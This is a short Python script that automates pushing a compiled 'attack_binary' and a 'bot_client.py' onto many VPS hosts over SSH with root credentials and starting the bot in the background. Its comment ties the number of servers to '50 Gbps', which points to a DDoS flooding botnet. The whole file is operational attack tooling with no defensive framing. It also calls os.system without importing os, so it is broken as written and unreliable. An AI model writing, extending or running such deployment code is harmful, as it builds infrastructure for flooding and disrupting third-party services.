#!/usr/bin/env python3
# deploy.py – Deploy bot to multiple VPS automatically
import paramiko
import time
import sys

VPS_LIST = [
    {"ip": "192.168.1.1", "user": "root", "pass": "password", "port": 22},
    # Add as many as you have (50 for 50 Gbps)
]

def deploy_to_vps(vps):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        ssh.connect(vps['ip'], port=vps.get('port',22), username=vps['user'], password=vps['pass'], timeout=10)
        sftp = ssh.open_sftp()
        sftp.put("attack_binary", "/tmp/attack_binary")
        sftp.put("bot_client.py", "/tmp/bot_client.py")
        sftp.close()
        ssh.exec_command("chmod +x /tmp/attack_binary")
        ssh.exec_command("pkill -f bot_client.py || true")
        ssh.exec_command("nohup python3 /tmp/bot_client.py > /var/log/bot.log 2>&1 &")
        print(f"✅ Deployed to {vps['ip']}")
    except Exception as e:
        print(f"❌ Failed {vps['ip']}: {e}")
    finally:
        ssh.close()

def main():
    # First compile binary
    os.system("gcc -O3 -pthread -o attack_binary attack_binary.c")
    for vps in VPS_LIST:
        deploy_to_vps(vps)
        time.sleep(1)

if __name__ == "__main__":
    main()